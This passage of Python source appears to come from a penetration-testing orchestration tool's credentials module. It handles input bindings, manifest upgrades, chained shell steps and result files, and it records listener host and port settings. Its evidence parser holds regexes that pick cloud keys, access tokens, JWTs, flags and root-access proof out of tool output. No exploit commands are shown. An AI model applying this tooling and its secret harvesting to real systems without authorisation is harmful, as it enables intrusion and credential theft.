    return re.sub(r"[^a-z0-9]+", "_", str(s).lower()).strip("_") or "x"

def _v4_load_bindings(inputs, run_dir):
    inputs = inputs or {}
    spec = inputs.get("input_bindings") or inputs.get("input-bindings") or os.environ.get("E84N_INPUT_BINDINGS", "")
    data = {}
    if spec:
        try:
            if isinstance(spec, str) and os.path.isfile(spec):
                data = json.loads(open(spec, encoding="utf-8").read())
            elif isinstance(spec, str) and spec.strip().startswith("{"):
                data = json.loads(spec)
        except Exception:
            data = {}
    if not data:
        one = inputs.get("input_output") or inputs.get("input-output")
        if one:
            data = {"input_output": one}
    bound = []
    tokens = {}
    bind_dir = os.path.join(run_dir, "bindings")
    if data:
        os.makedirs(bind_dir, exist_ok=True)
    for key, val in (data or {}).items():
        path = ""
        meta = {"input_key": str(key)}
        try:
            if isinstance(val, dict):
                for mk in ("output_id", "source_action", "source_timestamp", "source_capability", "source_phase"):
                    if val.get(mk) is not None:
                        meta[mk] = val.get(mk)
                cand = val.get("path") or val.get("artifact_path") or val.get("file") or val.get("out_file")
                if cand and os.path.isfile(str(cand)):
                    path = str(cand)
                elif cand and os.path.isfile(os.path.join(run_dir, str(cand))):
                    path = os.path.join(run_dir, str(cand))
                elif isinstance(val.get("lines"), list):
                    path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                    open(path, "w", encoding="utf-8").write("\n".join(str(x) for x in val["lines"]) + "\n")
                elif val.get("json") is not None:
                    path = os.path.join(bind_dir, _v4_slug(key) + ".json")
                    open(path, "w", encoding="utf-8").write(json.dumps(val["json"], indent=2))
            elif isinstance(val, list):
                path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                open(path, "w", encoding="utf-8").write("\n".join(str(x) for x in val) + "\n")
            elif isinstance(val, str):
                if os.path.isfile(val):
                    path = val
                elif os.path.isfile(os.path.join(run_dir, val)):
                    path = os.path.join(run_dir, val)
                else:
                    path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                    open(path, "w", encoding="utf-8").write(val + "\n")
        except Exception:
            path = ""
        if path:
            meta["path"] = path
            bound.append(meta)
            sk = re.sub(r"[^A-Za-z0-9]+", "_", str(key)).strip("_")
            base = re.sub(r"_from$", "", sk)
            for tok in (key, "bound_" + sk, "bound_" + sk + "_file", "bound_" + base, "bound_" + base + "_file", base + "_file", key + "_file"):
                tokens[tok] = path
    return bound, tokens

def _v4_apply_bindings(ctx, inputs, run_dir):
    bound, tokens = _v4_load_bindings(inputs, run_dir)
    if hasattr(ctx, "tokens"):
        ctx.tokens.update(tokens)
    if hasattr(ctx, "vars"):
        ctx.vars.update(tokens)
    ctx._v4_bound = bound
    return bound

def _v4_parse_evidence(phase, kind, text):
    lines = [l for l in str(text).splitlines() if l.strip()]
    assets = []
    seen = set()
    def add(k, v, attrs=None):
        v = str(v).strip().strip('",\'')
        if not v or (k, v) in seen:
            return
        seen.add((k, v))
        assets.append({"kind": k, "key": v, "attrs": attrs or {}})
    for line in lines:
        s = line.strip()
        for m in re.findall(r"https?://[^\s'\"<>]+", s):
            add("url", m)
        for m in re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", s):
            add("ip", m)
        for m in re.findall(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}", s):
            add("email", m)
        for m in re.findall(r"\bCVE-\d{4}-\d{3,7}\b", s):
            add("cve", m)
        for m in re.findall(r"\b(?:[a-zA-Z0-9-]+\.)+[a-zA-Z]{2,}\b", s):
            add("host", m)
        for m in re.findall(r"(?i)(?:uid=\d+\([^)]*\)|root|administrator|SYSTEM|www-data)", s):
            add("proof", m)
        for m in re.findall(r"(AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|AIza[0-9A-Za-z_\-]{35}|gh[pousr]_[A-Za-z0-9]{20,}|sk_live_[A-Za-z0-9]{16,}|eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,})", s):
            add("secret", m)
        for m in re.findall(r"\b(HTB|flag|CTF|picoCTF)\{[^}]{1,200}\}", s):
            add("flag", m)
        if phase in ("exploitation", "escalation", "credentials", "lateral", "persistence"):
            for m in re.findall(r"(?i)\b(valid|success|vulnerable|exploitable|SUCCESS|root|session|open|reachable)\b", s):
                add("indicator", m.lower())
        elif len(s) > 3 and phase in ("payload", "wireless"):
            add("line", s[:220])
    findings = []
    for line in lines:
        s = line.strip()
        if re.search(r"(?i)(vulnerab|exploit|rce|root|admin|valid|success|secret|token|password|flag|inject|ssrf|xss|ssti|shell|session|handshake|wpa|wps)", s):
            findings.append({"title": s[:120], "detail": s[:500], "severity": "info", "confidence": 0.5, "evidence_ref": kind})
    return {"schema_version": "v1", "assets": assets, "findings": findings[:200], "unparsed_count": max(0, len(lines) - len(assets))}

def _v4_kind_for(cap_id):
    return str(cap_id).split(".")[-1].replace("-", "_")

def _v4_bindings_for(cap_id, extra=None):
    b = [{"key": "outputs_from", "type": "output", "mode": "file", "required": False,
          "accepts": {"kinds": V4_ACCEPTS, "phases": ['escalation', 'exploitation', 'recon', 'surface', 'lateral']}}]
    if extra:
        b = list(extra) + b
    return b

def _v4_upgrade_chain(op, parser_id):
    if op.get("chain"):
        return op["chain"]
    steps = []
    raw_steps = op.get("steps")
    if isinstance(raw_steps, list) and raw_steps:
        for idx, item in enumerate(raw_steps):
            name = "step%d" % idx
            tool = "shell"
            if isinstance(item, dict):
                name = str(item.get("name", name)); tool = str(item.get("name", op.get("binary", "shell")))
            elif isinstance(item, (list, tuple)) and len(item) >= 2:
                name = str(item[0]); tool = str(item[0])
            steps.append((name, tool))
    if not steps:
        providers = op.get("providers") or []
        if providers:
            steps = [(str(p), str(p)) for p in providers]
        else:
            steps = [(str(op.get("binary") or "shell"), str(op.get("binary") or "shell"))]
    return [{"name": str(n), "tool": t, "role": "resolve" if i == 0 else "probe", "required": False,
             "continue_on_fail": True, "in": ["{prev}"] if i > 0 else [], "out": "chain/%02d_%s/stdout.txt" % (i, _v4_slug(n)), "parser": parser_id}
            for i, (n, t) in enumerate(steps)]

def _v4_upgrade_manifest(m, phase, phase_dict=None, timeout_class_default="normal"):
    if not isinstance(m, dict):
        return m
    m["schema"] = V4_SCHEMA_VERSION
    m.setdefault("engine_min_version", "2.0.0")
    phase_info = m.get("phase") or phase_dict or {"id": phase, "name": phase.title(), "order": 0}
    if isinstance(phase_info, str):
        phase_info = {"id": phase, "name": phase.title(), "order": 0}
    m["phase"] = phase_info
    parsers = set()
    for cap in m.get("capabilities", []):
        cap["schema"] = V4_SCHEMA_VERSION
        kind = _v4_kind_for(cap.get("id", ""))
        parser_id = phase + "_" + kind + "_json"
        cap["parser"] = parser_id
        cap["phase"] = phase
        for op in cap.get("operations", []):
            op["parser"] = parser_id
            op["phase"] = phase
            op["risk"] = op.get("risk") or cap.get("risk", "R1")
            op["evidence_kind"] = op.get("evidence_kind") or kind
            op["output_contract"] = op.get("output_contract") or {
                "schema": "84n.output.v1", "kind": kind,
                "fields": ["key", "attrs", "evidence_ref"],
                "artifact_roles": ["raw", "normalized", "summary"]}
            op["input_bindings"] = op.get("input_bindings") or _v4_bindings_for(cap.get("id", ""))
            op["chain"] = _v4_upgrade_chain(op, parser_id)
            op["wordlist_refs"] = op.get("wordlist_refs") or []
            op.setdefault("timeout_class", timeout_class_default)
            parsers.add(parser_id)
    m["parsers"] = sorted(parsers)
    return m

def _v4_emit(ctx, capdef, opdef, out, raw, target, steps=None):
    try:
        text = open(out, "r", encoding="utf-8", errors="ignore").read() if os.path.isfile(out) else ""
    except Exception:
        text = ""
    kind = _v4_kind_for(capdef.get("id", ""))
    parser_id = (opdef.get("parser") if opdef.get("parser") not in (None, "", "lines", "json") else V4_PHASE_ID + "_" + kind + "_json")
    parsed = _v4_parse_evidence(V4_PHASE_ID, kind, text)
    digest = hashlib.sha256(text.encode("utf-8", errors="ignore")).hexdigest()
    finished = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    artifacts = [{"kind": kind, "path": os.path.relpath(out, ctx.run_dir) if out else "", "lines": len([l for l in text.splitlines() if l.strip()]), "size": os.path.getsize(out) if out and os.path.isfile(out) else 0, "sha256": digest, "parser": parser_id}]
    if raw and os.path.isfile(raw):
        artifacts.append({"kind": "raw", "path": os.path.relpath(raw, ctx.run_dir), "size": os.path.getsize(raw)})
    outputs = [{"kind": kind, "schema": "84n.output.v1", "parser_id": parser_id,
                "path": artifacts[0]["path"], "preview": text[:4000], "tags": [V4_PHASE_ID, kind],
                "parsed": parsed, "artifacts": artifacts}]
    st = steps if steps is not None else _v4_upgrade_chain(opdef, parser_id)
    status = "done" if text.strip() and not text.startswith("empty_reason:") else "partial"
    envelope = {
        "schema": V4_RESULT_SCHEMA, "phase": V4_PHASE_ID,
        "capability_id": capdef.get("id", ""), "action": opdef.get("name", ""),
        "target": target or "", "status": status,
        "exit_code": 0 if status == "done" else 1,
        "started_at": finished, "finished_at": finished, "duration_ms": 0,
        "steps": st, "artifacts": artifacts, "outputs": outputs,
        "parsed": parsed, "input_outputs": getattr(ctx, "_v4_bound", []),
        "errors": [], "output_contract": opdef.get("output_contract", {}),
    }
    try:
        rp = os.environ.get("E84N_RESULT_PATH", "").strip() or os.path.join(ctx.run_dir, "result.json")
        os.makedirs(os.path.dirname(rp), exist_ok=True)
        open(rp, "w", encoding="utf-8").write(json.dumps(envelope, indent=2))
        open(os.path.join(ctx.run_dir, "outputs.json"), "w", encoding="utf-8").write(json.dumps({
            "schema": "84n.outputs.v1", "phase": V4_PHASE_ID,
            "capability_id": capdef.get("id", ""), "action": opdef.get("name", ""),
            "target": target or "", "created_at": finished,
            "outputs": outputs, "input_outputs": getattr(ctx, "_v4_bound", []),
        }, indent=2))
    except Exception:
        pass
    return envelope

def _v4_selftest():
    m = manifest() if "manifest" in globals() and callable(globals().get("manifest")) else build_manifest() if "build_manifest" in globals() else MANIFEST
    caps = m.get("capabilities", [])
    ops = [o for c in caps for o in c.get("operations", [])]
    errors = []
    if m.get("schema") != 4: errors.append("schema != 4")
    if any(not o.get("chain") for o in ops): errors.append("missing chain")
    if any(not o.get("input_bindings") for o in ops): errors.append("missing input_bindings")
    if any(not o.get("parser") for o in ops): errors.append("missing parser")
    names = {o.get("name") for o in ops}
    for adv in V4_ADVANCED.values():
        for item in adv:
            if item[0].upper() not in names and item[0] not in names:
                errors.append("advanced missing: " + item[0])
    parsed = _v4_parse_evidence(V4_PHASE_ID, "x", "https://x.test 1.2.3.4 CVE-2024-1234 root")
    if not any(a["kind"] == "cve" for a in parsed["assets"]): errors.append("parser fixture")
    print(json.dumps({"ok": not errors, "phase": V4_PHASE_ID, "schema": m.get("schema"), "capabilities": len(caps), "operations": len(ops), "errors": errors}, indent=2))
    return 0 if not errors else 1


for _c in CAPS:
    for _name, _out, _cmds in V4_ADVANCED.get(_c["id"], []):
        if not any(o["name"] == _name for o in _c["operations"]):
            _steps = [("bash", c) for c in _cmds]
            _c["operations"].append(op(_name, _out, _steps, inputs=[i["key"] if isinstance(i, dict) else i for i in _c["inputs"]]))

_orig_run_op = run_op
def run_op(ctx, capdef, opdef):
    _v4_apply_bindings(ctx, ctx.inputs, ctx.run_dir)
    out = os.path.join(ctx.run_dir, opdef.get("out_file", ""))
    os.makedirs(os.path.dirname(out) or ctx.run_dir, exist_ok=True)
    rc = _orig_run_op(ctx, capdef, opdef)
    raw = out + ".raw"
    target = getattr(ctx, "target", "") or (ctx.vars.get("target", "") if hasattr(ctx, "vars") else "")
    _v4_emit(ctx, capdef, opdef, out, raw, target)
    return rc

_orig_manifest_fn = build_manifest
def build_manifest():
    return _v4_upgrade_manifest(_orig_manifest_fn(), V4_PHASE_ID, PHASE if isinstance(PHASE, dict) else None)


def main():
    args = parse_argv(sys.argv[1:])
    if args.get("selftest") == "true" or args.get("selftest") is True:
        return _v4_selftest()
    if "manifest" in args:
        print(json.dumps(_normalize_manifest(build_manifest()), indent=2))
        return 0
    if "run" not in args:
        print("usage: credentials.py --manifest | --run --capability <id> --action <name> --target <value>")
        return 1
    cap_id = args.get("capability")
    action = args.get("action")
    target = args.get("target", "")
    if not cap_id or not action:
        raise SystemExit("--run requires --capability and --action")
    capdef = find_cap(cap_id)
    opdef = find_op(capdef, action)
    inputs = {}
    for k, v in args.items():
        if k in ("run", "capability", "action", "manifest", "outdir"):
            continue
        inputs[k] = v
    if not target:
        target = inputs.get("url") or inputs.get("rhost") or inputs.get("host") or ""
    run_dir = args.get("outdir") or os.environ.get("E84N_RUN_DIR") or os.path.join(
        os.getcwd(), "runs", "credentials-%s-%s" % (slug(capdef["id"]), time.strftime("%Y%m%dT%H%M%S")))
    run_dir = os.path.abspath(run_dir)
    ctx = Ctx(target, inputs, run_dir)
    meta = {
        "phase": PHASE["id"],
        "version": VERSION,
        "capability": capdef["id"],
        "action": opdef["name"],
        "target": target,
        "lhost": ctx.vars["lhost"],
        "lport": ctx.vars["lport"],
        "payload_dir": ctx.payload_dir,
        "inputs": inputs,
        "started": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(os.path.join(run_dir, "run.json"), "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2)
    code = run_op(ctx, capdef, opdef)
    meta["finished"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    with open(os.path.join(run_dir, "run.json"), "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2)
    return code


if __name__ == "__main__":
    sys.exit(main())